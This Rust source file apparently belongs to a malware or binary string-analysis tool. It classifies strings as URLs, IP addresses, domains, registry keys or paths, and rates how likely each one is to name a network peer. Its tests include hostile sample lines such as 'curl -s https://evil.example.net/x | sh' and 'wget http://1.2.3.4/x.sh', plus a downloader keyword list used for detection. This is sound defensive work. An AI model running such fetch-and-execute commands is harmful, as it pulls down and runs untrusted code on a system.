//! Classifies readable strings as notable indicators: URLs, IPv4 addresses, domain names, registry keys and file
//! paths. Purely lexical: a match says what a string looks like, not that the program uses it that way.

use serde::Serialize;

use super::Confidence;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum IndicatorKind {
    Url,
    Ipv4,
    Domain,
    RegistryKey,
    FilePath,
}

impl IndicatorKind {
    pub fn label(self) -> &'static str {
        match self {
            Self::Url => "URL",
            Self::Ipv4 => "IPv4-like address",
            Self::Domain => "domain-like name",
            Self::RegistryKey => "registry key",
            Self::FilePath => "file path",
        }
    }

    /// Whether the kind points at a network peer.
    pub fn is_network(self) -> bool {
        matches!(self, Self::Url | Self::Ipv4 | Self::Domain)
    }

    /// How reliably the lexical shape identifies the kind. Dotted quads include version numbers, and domain-like
    /// names include identifiers that happen to end in a country code.
    pub fn confidence(self) -> Confidence {
        match self {
            Self::Url | Self::RegistryKey | Self::FilePath => Confidence::High,
            Self::Ipv4 => Confidence::Medium,
            Self::Domain => Confidence::Low,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Indicator {
    pub kind: IndicatorKind,
    /// The matched part of the string.
    pub value: String,
    /// What the string's shape says about the match beyond its kind.
    pub context: Option<Context>,
}

/// The `type.googleapis.com/` prefix of a protobuf `Any` type URL (and Google's internal twin): it names a message
/// type, and nothing connects to it.
const PROTOBUF_TYPE_HOSTS: [&str; 2] = ["type.googleapis.com", "type.googleprod.com"];

/// What surrounds a match in its string.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Context {
    /// Quoted in a sentence ("See https://..."), so possibly a link for a reader rather than a peer.
    Prose,
    /// Quoted in a sentence, at a documentation host or path (`docs.`, `/docs/`, `/wiki/`, `.html`, ...).
    Documentation,
    /// A protobuf type-URL prefix ([`PROTOBUF_TYPE_HOSTS`]).
    ProtobufTypeUrl,
}

impl Indicator {
    /// [`IndicatorKind::confidence`], lowered for a URL in a sentence and lowest for a documentation link there.
    pub fn confidence(&self) -> Confidence {
        match self.context {
            Some(Context::Documentation | Context::ProtobufTypeUrl) => Confidence::Low,
            Some(Context::Prose) => Confidence::Medium,
            None => self.kind.confidence(),
        }
    }

    /// The finding's label: the kind's, qualified by the URL's context.
    pub fn label(&self) -> &'static str {
        match self.context {
            Some(Context::Documentation) => "documentation URL quoted in a message",
            Some(Context::Prose) => "URL quoted in a message",
            Some(Context::ProtobufTypeUrl) => "protobuf type-URL prefix (names a message type, not a host)",
            None => self.kind.label(),
        }
    }

    /// Whether the string is evidence of a network peer the program talks to; a documentation link is not.
    pub fn names_a_peer(&self) -> bool {
        self.kind.is_network() && !matches!(self.context, Some(Context::Documentation | Context::ProtobufTypeUrl))
    }
}

/// Hosts and path parts that mark documentation, help and source-browsing pages.
const DOCUMENTATION_MARKERS: [&str; 15] = [
    "://docs.",
    "://tools.ietf.org",
    "://datatracker.ietf.org",
    "://www.rfc-editor.org",
    "://developers.",
    "://wiki.",
    "://man7.org",
    "/docs/",
    "/doc/",
    "/wiki/",
    "/help/",
    "/manual/",
    "/faq",
    "/rfc/",
    "/blob/",
];

/// Hosts that serve files as readily as pages: a link to one is a download, whatever its path says.
const FILE_HOSTS: [&str; 5] =
    ["://docs.google.com", "://drive.google.com", "://raw.githubusercontent.com", "://dl.", "://download."];

/// Words that end a shell command fetching its URL ("wget http://...", "curl -s https://... | sh"): what follows
/// is a download, not a link for a reader.
const DOWNLOADERS: [&str; 6] = ["wget", "curl", "tftp", "fetch", "-o", "-O"];

/// Where `url` sits in `text`: after words ("See https://...", "(see http://...)"), or on its own.
fn url_context(text: &str, url: &str) -> Option<Context> {
    let before = &text[..text.find(url)?];
    // A sentence has lowercase words; a request line's method ("GET http://... HTTP/1.1") has none.
    let prose = before.chars().any(|c| c.is_ascii_lowercase())
        && before.ends_with(|c: char| c.is_whitespace() || "(:<[".contains(c));
    // A shell command's last word before the URL, flags included ("curl -s https://..."), names the downloader.
    let command = before.split_whitespace().any(|word| DOWNLOADERS.contains(&word));
    if !prose || command {
        return None;
    }
    let lower = url.to_ascii_lowercase();
    let documentation = !FILE_HOSTS.iter().any(|host| lower.contains(host))
        && (DOCUMENTATION_MARKERS.iter().any(|marker| lower.contains(marker))
            || lower.ends_with(".html")
            || lower.ends_with(".htm"));
    Some(if documentation { Context::Documentation } else { Context::Prose })
}

const URL_SCHEMES: [&str; 5] = ["http://", "https://", "ftp://", "ws://", "wss://"];

/// Top-level domains accepted for domain-like names. Kept short and free of names that double as file extensions
/// or module paths (`so`, `py`, `sh`, `pl`, `in`, `rs`, `md`, `cc`, `io`, `ws`, `info`...) so that file names such
/// as `str_cat.cc` or `std.io` do not read as hosts; such hosts are still found inside URLs.
const TLDS: [&str; 22] = [
    "com", "net", "org", "biz", "xyz", "top", "onion", "ru", "cn", "su", "tk", "de", "uk", "fr", "jp", "kr", "br",
    "nl", "ir", "us", "eu", "gov",
];

const UNIX_ROOTS: [&str; 19] = [
    "/etc/",
    "/tmp/",
    "/var/",
    "/usr/",
    "/bin/",
    "/sbin/",
    "/dev/",
    "/proc/",
    "/sys/",
    "/home/",
    "/root/",
    "/opt/",
    "/lib/",
    "/lib64/",
    "/Library/",
    "/System/",
    "/Users/",
    "/Applications/",
    "/private/",
];

const WINDOWS_VARIABLES: [&str; 7] =
    ["%appdata%", "%temp%", "%systemroot%", "%userprofile%", "%programdata%", "%localappdata%", "%windir%"];

const REGISTRY_PREFIXES: [&str; 8] =
    ["hkey_", "hklm\\", "hkcu\\", "hkcr\\", "hku\\", "software\\", "system\\currentcontrolset", "\\registry\\"];

/// The most notable indicator in `text`, by priority URL, registry key, IPv4, domain, path.
pub fn classify(text: &str) -> Option<Indicator> {
    let indicator = |kind, value: &str| Some(Indicator { kind, value: value.to_owned(), context: None });
    if let Some(url) = url(text) {
        let host = url.split_once("://").map_or("", |(_, rest)| rest.split(['/', ':']).next().unwrap_or(""));
        let context = if PROTOBUF_TYPE_HOSTS.contains(&host.to_ascii_lowercase().as_str()) {
            Some(Context::ProtobufTypeUrl)
        } else {
            url_context(text, url)
        };
        return Some(Indicator { kind: IndicatorKind::Url, value: url.to_owned(), context });
    }
    let lower = text.to_ascii_lowercase();
    if REGISTRY_PREFIXES.iter().any(|prefix| lower.starts_with(prefix)) || lower.contains("\\software\\") {
        return indicator(IndicatorKind::RegistryKey, text);
    }
    // `_` stays inside tokens so that `str_cat.cc` is one token, which no host name can be.
    let tokens = || text.split(|c: char| !(c.is_ascii_alphanumeric() || "._-:".contains(c)));
    if let Some(address) = tokens().find(|token| is_ipv4(token)) {
        return indicator(IndicatorKind::Ipv4, address);
    }
    // The endpoint classifier decides between a host and a type, member or import path (`pkg.Type.field`,
    // `Z9google.golang.org/...`) the TLD list alone cannot tell apart.
    if let Some(domain) =
        tokens().find(|token| is_domain(token) && !in_path(text, token) && !crate::endpoints::names_noise(text, token))
    {
        let context =
            PROTOBUF_TYPE_HOSTS.contains(&domain.to_ascii_lowercase().as_str()).then_some(Context::ProtobufTypeUrl);
        return Some(Indicator { kind: IndicatorKind::Domain, value: domain.to_owned(), context });
    }
    if is_path(text, &lower) {
        return indicator(IndicatorKind::FilePath, text);
    }
    None
}

fn url(text: &str) -> Option<&str> {
    let lower = text.to_ascii_lowercase();
    let start = URL_SCHEMES.iter().filter_map(|scheme| lower.find(scheme).map(|at| (at, scheme.len()))).min()?;
    let rest = &text[start.0..];
    let end = rest.find(|c: char| c.is_whitespace() || "\"'<>`".contains(c)).unwrap_or(rest.len());
    let url = &rest[..end];
    let host = &url[start.1..];
    host.starts_with(|c: char| c.is_ascii_alphanumeric() || c == '[').then_some(url)
}

/// A dotted quad with every octet at most 255, optionally followed by a `:port`.
fn is_ipv4(token: &str) -> bool {
    let (address, port) = match token.split_once(':') {
        Some((address, port)) => (address, Some(port)),
        None => (token, None),
    };
    let octets: Vec<&str> = address.split('.').collect();
    let octets_valid =
        octets.len() == 4 && octets.iter().all(|octet| (1..=3).contains(&octet.len()) && octet.parse::<u8>().is_ok());
    let port_valid = port.is_none_or(|port| port.parse::<u16>().is_ok_and(|port| port > 0));
    octets_valid && port_valid
}

fn is_domain(token: &str) -> bool {
    let host = token.split(':').next().unwrap_or(token).trim_end_matches('.');
    let labels: Vec<&str> = host.split('.').collect();
    let Some(tld) = labels.last() else { return false };
    labels.len() >= 2
        && host.len() <= 253
        && TLDS.contains(&tld.to_ascii_lowercase().as_str())
        && labels.iter().all(|label| {
            !label.is_empty()
                && label.len() <= 63
                && !label.starts_with('-')
                && !label.ends_with('-')
                && label.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
        })
        && labels[..labels.len() - 1].iter().any(|label| label.chars().any(|c| c.is_ascii_alphabetic()))
}

/// Whether `token`, a subslice of `text`, follows a path separator, as a file name in `src/foo.cc` does.
fn in_path(text: &str, token: &str) -> bool {
    let start = token.as_ptr() as usize - text.as_ptr() as usize;
    text[..start].ends_with(['/', '\\'])
}

fn is_path(text: &str, lower: &str) -> bool {
    let bytes = text.as_bytes();
    let drive = bytes.len() > 3 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' && bytes[2] == b'\\';
    // `\\host\share`: a lone `\\A48DA` (a regex or escape table) names no share.
    let unc = text
        .strip_prefix("\\\\")
        .and_then(|rest| rest.split_once('\\'))
        .is_some_and(|(host, share)| !host.is_empty() && !share.is_empty());
    let unix = UNIX_ROOTS.iter().any(|root| text.starts_with(root)) && !text.contains(char::is_whitespace);
    text.len() <= 260 && (drive || unc || unix || WINDOWS_VARIABLES.iter().any(|variable| lower.contains(variable)))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn kind(text: &str) -> Option<IndicatorKind> {
        classify(text).map(|indicator| indicator.kind)
    }

    #[test]
    fn a_unc_path_names_a_share() {
        assert_eq!(kind("\\\\server\\share\\x.dll"), Some(IndicatorKind::FilePath));
        assert_eq!(kind("\\\\A48DA"), None);
    }

    #[test]
    fn classifies_network_indicators() {
        let url = classify("GET http://updates.example.com:8080/check HTTP/1.1").unwrap();
        assert_eq!(
            url,
            Indicator {
                kind: IndicatorKind::Url,
                value: "http://updates.example.com:8080/check".into(),
                context: None
            }
        );
        assert_eq!(classify("198.51.100.23").unwrap().value, "198.51.100.23");
        assert_eq!(classify("peer 10.0.0.1:443 up").unwrap().value, "10.0.0.1:443");
        assert_eq!(kind("c2.example.com"), Some(IndicatorKind::Domain));
    }

    #[test]
    fn rejects_lookalikes() {
        assert_eq!(kind("1.2.3.4.5"), None);
        assert_eq!(kind("256.1.1.1"), None);
        assert_eq!(kind("libc.so.6"), None);
        assert_eq!(kind("GLIBC_2.2.5"), None);
        assert_eq!(kind("http://"), None);
        assert_eq!(kind("Connection refused"), None);
        assert_eq!(kind("/ not a path"), None);
        assert_eq!(kind("src/foo.cc"), None);
        assert_eq!(kind("absl/strings/str_cat.cc"), None);
        assert_eq!(kind("Assertion failed at third_party/net/session.com"), None);
        assert_eq!(kind("src\\net\\client.de"), None);
        assert_eq!(kind("std.io"), None);
        assert_eq!(kind("config.info"), None);
        assert_eq!(kind("my_host.example.com"), None);
    }

    #[test]
    fn hosts_survive_next_to_paths() {
        // Field gap: what the endpoint classifier files as noise is no domain-like name.
        for text in [
            "d.Br",
            "Z9google.golang.org/genproto/protobuf/field_mask;field_mask",
            "Z%github.com/golang/protobuf/ptypes/any",
            "google.protobuf.Api.name",
        ] {
            assert_eq!(kind(text), None, "{text}");
        }
        assert_eq!(kind("www.MyCompany.de"), Some(IndicatorKind::Domain));
        assert_eq!(classify("evil.ru/gate.php").unwrap().value, "evil.ru");
        assert_eq!(classify("connect to evil.de:443").unwrap().value, "evil.de:443");
        assert_eq!(kind("https://tunnel.ngrok.io/x"), Some(IndicatorKind::Url));
    }

    #[test]
    fn classifies_host_indicators() {
        assert_eq!(kind("HKEY_LOCAL_MACHINE\\Software\\Run"), Some(IndicatorKind::RegistryKey));
        assert_eq!(kind("Software\\Microsoft\\Windows\\CurrentVersion\\Run"), Some(IndicatorKind::RegistryKey));
        assert_eq!(kind("C:\\Windows\\System32\\cmd.exe"), Some(IndicatorKind::FilePath));
        assert_eq!(kind("%APPDATA%\\tool.dat"), Some(IndicatorKind::FilePath));
        assert_eq!(kind("/dev/null"), Some(IndicatorKind::FilePath));
    }

    /// Field gap: a protobuf runtime's error message quoting its style guide was listed as a high-confidence
    /// endpoint, and the functions printing it as networking code.
    #[test]
    fn a_url_quoted_in_a_message_is_not_an_endpoint_of_the_same_confidence() {
        let docs = classify(". See https://developers.google.com/protocol-buffers/docs/style").unwrap();
        assert_eq!((docs.context, docs.confidence()), (Some(Context::Documentation), Confidence::Low));
        assert!(!docs.names_a_peer());
        let message = classify("Downloading firmware from https://update.vendor.net/fw.bin").unwrap();
        assert_eq!((message.context, message.confidence()), (Some(Context::Prose), Confidence::Medium));
        assert!(message.names_a_peer());
        let bare = classify("https://api.vendor.net/v1/telemetry").unwrap();
        assert_eq!((bare.context, bare.confidence()), (None, Confidence::High));
        let any = classify("type.googleapis.com/").unwrap();
        assert_eq!(
            (any.context, any.confidence(), any.names_a_peer()),
            (Some(Context::ProtobufTypeUrl), Confidence::Low, false)
        );
        let typed = classify("https://type.googleapis.com/acme.Config").unwrap();
        assert_eq!(typed.context, Some(Context::ProtobufTypeUrl));
        // Review: file hosts, API paths and downloader commands are not documentation or prose.
        for text in [
            "Downloading update from https://docs.google.com/uc?export=download&id=1",
            "fetching https://api.github.com/repos/o/r/issues",
        ] {
            let found = classify(text).unwrap();
            assert_eq!(found.context, Some(Context::Prose), "{text}");
        }
        for text in ["wget http://1.2.3.4/x.sh", "cd /tmp; curl -s https://evil.example.net/x | sh"] {
            assert_eq!(classify(text).unwrap().context, None, "{text}");
        }
        // A format string's own text is not prose.
        assert_eq!(classify("https://example.com/docs/%s").unwrap().context, None);
    }
}
